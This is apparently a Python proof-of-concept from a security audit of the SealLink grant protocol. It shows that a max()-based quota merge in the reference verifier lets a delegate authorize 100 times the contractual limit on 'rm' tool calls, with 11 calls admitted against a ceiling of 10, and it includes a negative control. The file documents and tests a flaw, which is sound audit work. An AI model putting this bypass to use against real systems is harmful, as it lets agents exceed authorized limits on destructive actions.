#!/usr/bin/env python3
"""PoC C1-05 (F-05, HIGH, Class I): R8.5 Whole-Parent & Contract Multi-Capability
Quota Amplification via Cross-Capability max() + Window Contamination False Refusal.

Proves against unmodified SealLink v1.0.0-draft.24 (58ab5b5af4d1a8c1):
  1. Positive Exploit A (100x Multi-Capability Quota Amplification, End-to-End):
     A contract machine_terms + delegable root_grant declare two capabilities on
     action "agent/tool":
       - Cap A: where={tool_name == "ls"}, quota (calls, tool, count, term) max="1000"
       - Cap B: where={tool_name == "rm"}, quota (calls, tool, count, term) max="10"
     Because seallink_ref.py:3386 collapses parent capabilities via
     `root_caps[key] = max(root_caps.get(key, 0), int(q["max"]))`, a delegate
     sets `pools = [max="1000"]` and allocates 100 rows narrowing ONLY Cap B
     (tool_name == "rm", max="10" each -> 1,000 total `rm` calls, 100x the
     parent & contract ceiling of 10!).
     Demonstrates BOTH sl.check_whole_parent_budget_r85 == True AND end-to-end
     Tier1Verifier.admit_and_reserve ADMITting 11 `rm` invocations across child
     row 1 (10 calls) + child row 2 (11th call), breaching the contract & root
     ceiling of 10!
  2. Positive Exploit B (Cross-Capability Window Contamination False Refusal):
     When Cap A (ls) uses window="blocks:100" and Cap B (rm) uses window="term",
     a strictly lawful delegate narrowing ONLY Cap B (rm, window="term", max="5")
     is falsely rejected by check_whole_parent_budget_r85 due to
     root_windows_by_kru leaking Cap A's window onto Cap B.
  3. Negative Control:
     Removing Cap A (ls) leaves only Cap B (rm, max="10"); the exact same
     100-row delegate block fails check_whole_parent_budget_r85 and refuses
     CONTRACT_TERMS_MISMATCH in admit_and_reserve.
"""
import copy
import hashlib
import os
import sys

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
sys.path.insert(0, os.path.join(REPO_ROOT, "tools"))

import seallink_ref as sl
import seallink_verifier as sv

NET = "main"
GEN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
BASE_TIME = 1_760_000_000


def _h(label: str) -> str:
    return hashlib.sha256(label.encode()).hexdigest()


def _der_sig() -> str:
    return "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _mk_key(label: str) -> dict:
    sk = sl.deterministic_privkey(label)
    cpk = sl.compressed_pubkey(sk)
    xpk = sl.xonly_pubkey(sk)
    pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(pol)[0].hex()
    return {"cpk": cpk, "pol": pol, "sk": sk, "spk": spk, "xpk": xpk}


def _name_firstupdate_script(name: str, val_str: str, owner_pol: dict) -> str:
    spk, _ = sl.compile_script_policy(owner_pol)
    return (
        bytes([0x52])
        + sl._push_data(name.encode("utf-8"))
        + sl._push_data(b"\x22" * 20)
        + sl._push_data(val_str.encode("utf-8"))
        + bytes([0x6D, 0x6D])
        + spk
    ).hex()


def _ensure_fund(cd: dict, label: str, cpk: str) -> str:
    ftx = _h(f"fund-{label}")
    if ftx not in cd["txs"]:
        spk = sl.compile_script_policy({"kind": "key", "pk": cpk})[0].hex()
        cd["txs"][ftx] = {
            "block_hash": _h("blk-1"),
            "block_time": cd["block_times"]["1"],
            "confirmed_height": 1,
            "inputs": [],
            "outputs": {"0": {"script_pubkey_hex": spk, "value_sat": 100000}},
        }
    return ftx


def _add_name(cd: dict, name: str, k_own: dict, value_obj: dict, height: int) -> dict:
    val_str = sl.jcs_encode(value_obj).decode()
    txid = _h(f"reg-{name}")
    fu_spk = _name_firstupdate_script(name, val_str, k_own["pol"])
    cd["txs"][txid] = {
        "block_hash": _h(f"blk-{height}"),
        "block_time": cd["block_times"][str(height)],
        "confirmed_height": height,
        "inputs": [{"prev_txid": _ensure_fund(cd, name, k_own["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_own["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": fu_spk, "value_sat": 10000}},
    }
    cd["names"][name] = {
        "history_available": True,
        "history_truncated": False,
        "last_update_height": height,
        "owner_policy": k_own["pol"],
        "registration": {"txid": txid, "vout": 0},
        "updates": [
            {
                "block_hash": _h(f"blk-{height}"),
                "confirmed_height": height,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": fu_spk,
                "owner_authored": True,
                "owner_policy": k_own["pol"],
                "prev_owner_sighash_all": True,
                "txid": txid,
                "value": val_str,
                "vout": 0,
            }
        ],
        "value": val_str,
    }
    return {"name": name, "owner_policy": k_own["pol"], "registration": {"txid": txid, "vout": 0}}


def _add_utxo(cd: dict, label: str, k: dict, cre_h: int, count: int = 1) -> tuple[str, dict]:
    txid = _h(f"utxo-{label}")
    outs = {str(i): {"script_pubkey_hex": k["spk"], "value_sat": 5000} for i in range(count)}
    cd["txs"][txid] = {
        "block_hash": _h(f"blk-{cre_h}"),
        "block_time": cd["block_times"][str(cre_h)],
        "confirmed_height": cre_h,
        "inputs": [{"prev_txid": _ensure_fund(cd, label, k["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k["cpk"]]}],
        "outputs": outs,
    }
    return txid, {"script_policy": k["pol"], "txid": txid, "vout": 0}


def main() -> int:
    assert sv.jsonschema_available(), "jsonschema Draft 2020-12 MUST be installed"
    v = sv.Tier1Verifier(NET, GEN, enforce_schemas=True, require_jsonschema=True)

    tip_h = 100
    blocks = {_h(f"blk-{h}"): h for h in range(1, tip_h + 1)}
    block_times = {str(h): BASE_TIME + h * 600 for h in range(1, tip_h + 1)}
    tip_hash = _h(f"blk-{tip_h}")
    tip_time = block_times[str(tip_h)]
    cd: dict = {
        "best_header_height": tip_h,
        "block_times": block_times,
        "blocks": blocks,
        "clock_watermark": tip_time,
        "comparison_peers": [{"hash_at_tip": tip_hash, "healthy": True, "height": tip_h, "id": "p1"}],
        "genesis": GEN,
        "in_ibd": False,
        "names": {},
        "network": NET,
        "node_reachable": True,
        "now": tip_time,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": tip_hash, "height": tip_h},
            "start": {"hash": tip_hash, "height": tip_h},
        },
        "tip_first_sight": tip_time,
        "tip_hash": tip_hash,
        "tip_header_time": tip_time,
        "tip_height": tip_h,
        "txindex": True,
        "txs": {},
    }

    k_iss_own = _mk_key("c1-05-iss-own")
    k_iss_grant = _mk_key("c1-05-iss-grant")
    k_del = _mk_key("c1-05-delegate")
    k_del_seal = _mk_key("c1-05-del-seal")
    k_exec = _mk_key("c1-05-exec")
    k_rcpt = _mk_key("c1-05-rcpt")
    k_cseal = _mk_key("c1-05-cseal")
    k_rseal = _mk_key("c1-05-rseal")
    k_row = _mk_key("c1-05-row")

    iss_pin = _add_name(cd, "id/principal", k_iss_own, {"link": {"grant": k_iss_grant["xpk"]}}, 10)
    tgt = "station:d/agent-host:prod"
    exec_cfg = {
        "actions": ["agent/tool"],
        "key": k_exec["xpk"],
        "name": "d/agent-host",
        "station_slot_bindings": {tgt: iss_pin},
    }

    # Two distinct capabilities on agent/tool: ls capped at 1000, rm capped at 10!
    cap_ls = {
        "action": "agent/tool",
        "quotas": [{"kind": "seallink/count", "max": "1000", "resource": tgt, "unit": "calls", "window": "term"}],
        "target": tgt,
        "where": {"tool_name": {"eq": "ls"}},
    }
    cap_rm = {
        "action": "agent/tool",
        "quotas": [{"kind": "seallink/count", "max": "10", "resource": tgt, "unit": "calls", "window": "term"}],
        "target": tgt,
        "where": {"tool_name": {"eq": "rm"}},
    }

    # Contract committing to [cap_ls (max=1000), cap_rm (max=10)]
    cseal_tx, cseal_obj = _add_utxo(cd, "cseal", k_cseal, 20)
    clause_salt = _h("c1-05-clause-salt")
    clause_obj = {"machine_terms": {"capabilities": [cap_ls, cap_rm]}, "title": "Tool ceilings"}
    contract = {
        "clause_commitments": [sl.clause_commit(clause_salt, clause_obj)],
        "contract_salt": _h("c1-05-csalt"),
        "genesis": GEN,
        "machine_clause_indices": [0],
        "network": NET,
        "parties": [
            {
                "name_pin": iss_pin,
                "party_id": "principal",
                "role": "client",
                "signing_policy": {"m": 1, "pks": [k_iss_grant["xpk"]]},
            },
            {
                "party_id": "agent",
                "role": "agent",
                "signing_policy": {"m": 1, "pks": [k_rcpt["xpk"]]},
            },
        ],
        "profile": "agent-v1",
        "seal": cseal_obj,
        "type": "seallink-contract/1",
        "window": {"not_before_height": 10},
    }
    cid = sl.object_id(contract)
    assents = []
    assent_anchors: dict[str, str] = {}
    for pid, prole, sk, pname in (
        ("principal", "client", k_iss_grant["sk"], "id/principal"),
        ("agent", "agent", k_rcpt["sk"], None),
    ):
        ap = {
            "expires_at": tip_time + 3600,
            "genesis": GEN,
            "issued_at": block_times["50"] - 60,
            "network": NET,
            "nonce": _h(f"assent-{pid}"),
            "party_id": pid,
            "party_role": prole,
            "target_id": cid,
            "target_type": "seallink-contract/1",
            "type": "seallink-assent/1",
        }
        if pname is not None:
            ap["party_name"] = pname
        a_env = sl.sign_envelope(ap, [sk])
        assents.append(a_env)
        atx = _h(f"anchor-assent-{pid}")
        cd["txs"][atx] = {
            "block_hash": _h("blk-50"),
            "block_time": block_times["50"],
            "confirmed_height": 50,
            "inputs": [{"prev_txid": _ensure_fund(cd, f"ass-{pid}", k_iss_own["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_iss_own["cpk"]]}],
            "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, sl.content_addr(a_env)).hex(), "value_sat": 0}},
        }
        assent_anchors[pid] = atx

    # Row-coin tx with 100 outputs (ordinal 1..100) + seal+linkage txs (vout 0=seal, vout 1=linkage)
    row_tx, _ = _add_utxo(cd, "rows-100", k_row, 30, count=100)
    root_seal_tx, root_seal = _add_utxo(cd, "root-seal", k_rseal, 35, count=2)
    c1_seal_tx, child1_seal = _add_utxo(cd, "child1-seal", k_del_seal, 55, count=2)
    c2_seal_tx, child2_seal = _add_utxo(cd, "child2-seal", k_del_seal, 56, count=2)

    # Delegate block allocates 100 rows of ONLY cap_rm (100 * 10 = 1,000 rm calls = 100x amplification!)
    delegate_amp = {
        "child_seal_key": k_del_seal["cpk"],
        "groups": [
            {
                "ranges": [{"count": 100, "first": 0, "script_policy": k_row["pol"], "txid": row_tx}],
                "template": {
                    "capabilities": [cap_rm],
                    "executor": {"key": k_exec["xpk"], "name": "d/agent-host"},
                    "notary_mode": "none",
                    "recipient_rule": {"key": k_rcpt["xpk"], "mode": "exact_key"},
                },
            }
        ],
        "key": k_del["xpk"],
        "pools": [{"kind": "seallink/count", "max": "1000", "resource": tgt, "unit": "calls", "window": "term"}],
    }

    # --- POSITIVE EXPLOIT A: check_whole_parent_budget_r85 AND end-to-end admit_and_reserve ---
    ok_r85_amp, totals_amp = sl.check_whole_parent_budget_r85(delegate_amp, parent_capabilities=[cap_ls, cap_rm])
    assert ok_r85_amp is True and totals_amp[f"seallink/count|{tgt}|calls|term"] == 1000, (ok_r85_amp, totals_amp)

    def _iss_digest(grant_env: dict) -> str:
        gp = grant_env["payload"]
        prep = {
            "genesis": gp["genesis"],
            "grant_content_addr": sl.content_addr(grant_env),
            "grant_id": sl.object_id(gp),
            "type": "seallink-issuance/1",
        }
        if "contract_id" in gp:
            prep["contract_id"] = gp["contract_id"]
        return sl.signing_digest(prep).hex()

    root_gp = {
        "capabilities": [cap_ls, cap_rm],
        "contract_id": cid,
        "delegate": delegate_amp,
        "executor": {"key": k_exec["xpk"], "name": "d/agent-host"},
        "genesis": GEN,
        "issuer": {
            "name": iss_pin["name"],
            "owner_policy": iss_pin["owner_policy"],
            "registration": iss_pin["registration"],
            "role_policy": {"m": 1, "pks": [k_iss_grant["xpk"]]},
        },
        "network": NET,
        "not_after_height": 200,
        "not_before_height": 45,
        "recent_block": _h("blk-40"),
        "recipient": {"key": k_rcpt["xpk"], "mode": "key"},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": root_seal},
        "type": "seallink-grant/1",
    }
    root_grant = sl.sign_envelope(root_gp, [k_iss_grant["sk"]])
    root_gid = sl.object_id(root_gp)
    root_iss_tx = _h("iss-root-grant")
    cd["txs"][root_seal_tx]["outputs"]["1"]["spent_by_txid"] = root_iss_tx
    cd["txs"][root_iss_tx] = {
        "block_hash": _h("blk-50"),
        "block_time": block_times["50"],
        "confirmed_height": 50,
        "inputs": [{"prev_txid": root_seal_tx, "prev_vout": 1, "witness": [_der_sig(), k_rseal["cpk"]]}],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, _iss_digest(root_grant)).hex(), "value_sat": 0}},
    }

    # Create child grants for row 1 (ordinal=1) and row 2 (ordinal=2), each carrying rm max=10
    children = []
    for ordinal, cseal, cseal_tx in ((1, child1_seal, c1_seal_tx), (2, child2_seal, c2_seal_tx)):
        cgp = {
            "capabilities": [cap_rm],
            "contract_id": cid,
            "executor": {"key": k_exec["xpk"], "name": "d/agent-host"},
            "genesis": GEN,
            "network": NET,
            "not_after_height": 200,
            "not_before_height": 45,
            "parent": {"grant_id": root_gid, "ordinal": ordinal},
            "recent_block": _h("blk-40"),
            "recipient": {"key": k_rcpt["xpk"], "mode": "key"},
            "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": cseal},
            "type": "seallink-grant/1",
        }
        c_grant = sl.sign_envelope(cgp, [k_del["sk"]])
        c_gid = sl.object_id(cgp)
        c_itx = _h(f"iss-row-{ordinal}")
        cd["txs"][row_tx]["outputs"][str(ordinal - 1)]["spent_by_txid"] = c_itx
        cd["txs"][cseal_tx]["outputs"]["1"]["spent_by_txid"] = c_itx
        cd["txs"][c_itx] = {
            "block_hash": _h("blk-60"),
            "block_time": block_times["60"],
            "confirmed_height": 60,
            "inputs": [
                {"prev_txid": row_tx, "prev_vout": ordinal - 1, "witness": [_der_sig(), k_row["cpk"]]},
                {"prev_txid": cseal_tx, "prev_vout": 1, "witness": [_der_sig(), k_del_seal["cpk"]]},
            ],
            "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, _iss_digest(c_grant)).hex(), "value_sat": 0}},
        }
        children.append((c_grant, c_gid, c_itx))
    iss_row1_tx = children[0][2]

    # Execute 10 `rm` calls on row 1 + 11th `rm` call on row 2 -> ALL 11 ADMITted (breaching rm max=10)!
    j = sv.FencedJournal(_h("c1-05-journal"), write_token=1, chain_scope=(NET, GEN))
    raw_in = b'{"path":"/tmp/x"}'
    in_sha = hashlib.sha256(raw_in).hexdigest()
    admitted_rm_calls = 0
    for call_idx in range(11):
        c_grant, c_gid, c_itx = children[0] if call_idx < 10 else children[1]
        inv_p = {
            "action": "agent/tool",
            "arguments": {"input_sha256": in_sha, "max_output_bytes": "1024", "tool_name": "rm"},
            "executor": {"key": k_exec["xpk"], "name": "d/agent-host"},
            "exp": tip_time + 300,
            "genesis": GEN,
            "iat": tip_time - 10,
            "network": NET,
            "nonce": _h(f"rm-call-{call_idx}"),
            "proof_path": [{"grant_id": root_gid, "issuance_txid": root_iss_tx}, {"grant_id": c_gid, "issuance_txid": c_itx}],
            "target": tgt,
            "type": "seallink-invocation/1",
        }
        res_c = v.admit_and_reserve(
            sl.sign_envelope(inv_p, [k_rcpt["sk"]]),
            {
                "assent_anchors": assent_anchors,
                "contract": contract,
                "contract_assents": assents,
                "disclosed_clauses": {"0": {"clause": clause_obj, "salt_hex": clause_salt}},
                "grants": [root_grant, c_grant],
            },
            sv.ChainView(cd),
            j,
            exec_cfg,
            raw_input_bytes=raw_in,
        )
        assert res_c.verdict == "ADMIT", f"Call {call_idx + 1} failed: {res_c}"
        admitted_rm_calls += 1
    assert admitted_rm_calls == 11

    # --- POSITIVE EXPLOIT B: Cross-capability window contamination falsely rejects lawful delegate ---
    cap_ls_blk = copy.deepcopy(cap_ls)
    cap_ls_blk["quotas"][0]["window"] = "blocks:100"
    cap_ls_blk["quotas"][0]["max"] = "50"
    lawful_del = copy.deepcopy(delegate_amp)
    lawful_del["pools"] = [{"kind": "seallink/count", "max": "10", "resource": tgt, "unit": "calls", "window": "term"}]
    lawful_del["groups"][0]["ranges"][0]["count"] = 1
    lawful_del["groups"][0]["template"]["capabilities"][0]["quotas"][0]["max"] = "5"
    ok_r85_contam, _ = sl.check_whole_parent_budget_r85(lawful_del, parent_capabilities=[cap_ls_blk, cap_rm])
    assert ok_r85_contam is False, "Expected cross-capability window contamination false refusal"

    # --- NEGATIVE CONTROL: Single-capability parent (rm max=10 only) refuses 100-row amp ---
    ok_r85_nc, _ = sl.check_whole_parent_budget_r85(delegate_amp, parent_capabilities=[cap_rm])
    assert ok_r85_nc is False, "Negative control MUST refuse 100x amplification without unrelated ls cap"

    # Also prove admit_and_reserve refuses CONTRACT_TERMS_MISMATCH when contract has only cap_rm (max=10)
    clause_nc = {"machine_terms": {"capabilities": [cap_rm]}, "title": "RM only"}
    contract_nc = copy.deepcopy(contract)
    contract_nc["clause_commitments"] = [sl.clause_commit(clause_salt, clause_nc)]
    cid_nc = sl.object_id(contract_nc)
    assents_nc = []
    assent_anchors_nc: dict[str, str] = {}
    for pid, prole, sk, pname in (
        ("principal", "client", k_iss_grant["sk"], "id/principal"),
        ("agent", "agent", k_rcpt["sk"], None),
    ):
        ap_nc = {
            "expires_at": tip_time + 3600,
            "genesis": GEN,
            "issued_at": block_times["50"] - 60,
            "network": NET,
            "nonce": _h(f"assent-nc-{pid}"),
            "party_id": pid,
            "party_role": prole,
            "target_id": cid_nc,
            "target_type": "seallink-contract/1",
            "type": "seallink-assent/1",
        }
        if pname is not None:
            ap_nc["party_name"] = pname
        a_env_nc = sl.sign_envelope(ap_nc, [sk])
        assents_nc.append(a_env_nc)
        atx_nc = _h(f"anchor-assent-nc-{pid}")
        cd["txs"][atx_nc] = {
            "block_hash": _h("blk-50"),
            "block_time": block_times["50"],
            "confirmed_height": 50,
            "inputs": [{"prev_txid": _ensure_fund(cd, f"ass-nc-{pid}", k_iss_own["cpk"]), "prev_vout": 0, "witness": [_der_sig(), k_iss_own["cpk"]]}],
            "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, sl.content_addr(a_env_nc)).hex(), "value_sat": 0}},
        }
        assent_anchors_nc[pid] = atx_nc
    root_gp_nc = copy.deepcopy(root_gp)
    root_gp_nc["contract_id"] = cid_nc
    root_grant_nc = sl.sign_envelope(root_gp_nc, [k_iss_grant["sk"]])
    root_gid_nc = sl.object_id(root_gp_nc)
    cgp_nc = {
        "capabilities": [cap_rm],
        "contract_id": cid_nc,
        "executor": {"key": k_exec["xpk"], "name": "d/agent-host"},
        "genesis": GEN,
        "network": NET,
        "not_after_height": 200,
        "not_before_height": 45,
        "parent": {"grant_id": root_gid_nc, "ordinal": 1},
        "recent_block": _h("blk-40"),
        "recipient": {"key": k_rcpt["xpk"], "mode": "key"},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": child1_seal},
        "type": "seallink-grant/1",
    }
    c_grant_nc = sl.sign_envelope(cgp_nc, [k_del["sk"]])
    c_gid_nc = sl.object_id(cgp_nc)
    inv_nc = sl.sign_envelope(
        {
            "action": "agent/tool",
            "arguments": {"input_sha256": in_sha, "max_output_bytes": "1024", "tool_name": "rm"},
            "executor": {"key": k_exec["xpk"], "name": "d/agent-host"},
            "exp": tip_time + 300,
            "genesis": GEN,
            "iat": tip_time - 10,
            "network": NET,
            "nonce": _h("rm-call-nc"),
            "proof_path": [{"grant_id": root_gid_nc, "issuance_txid": root_iss_tx}, {"grant_id": c_gid_nc, "issuance_txid": iss_row1_tx}],
            "target": tgt,
            "type": "seallink-invocation/1",
        },
        [k_rcpt["sk"]],
    )
    res_nc = v.admit_and_reserve(
        inv_nc,
        {
            "assent_anchors": assent_anchors_nc,
            "contract": contract_nc,
            "contract_assents": assents_nc,
            "disclosed_clauses": {"0": {"clause": clause_nc, "salt_hex": clause_salt}},
            "grants": [root_grant_nc, c_grant_nc],
        },
        sv.ChainView(cd),
        sv.FencedJournal(_h("c1-05-j-nc"), write_token=1, chain_scope=(NET, GEN)),
        exec_cfg,
        raw_input_bytes=raw_in,
    )
    assert res_nc.verdict == "REFUSE" and res_nc.refusal_code == "CONTRACT_TERMS_MISMATCH", f"NC got {res_nc}"

    print("[PASS] poc_c1_05_r85_quota_amplification:")
    print(f"  Exploit A (multi-cap ls=1000 + rm=10 -> 100 rm rows):  R8.5={ok_r85_amp}, admit_and_reserve ADMITted {admitted_rm_calls}/10 rm calls!")
    print(f"  Exploit B (cross-cap window blocks:100 vs term):       lawful delegate FALSELY REFUSED ({ok_r85_contam})")
    print(f"  Negative Control (single-cap rm=10 only):              R8.5={ok_r85_nc}, admit_and_reserve={res_nc.verdict} {res_nc.refusal_code}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
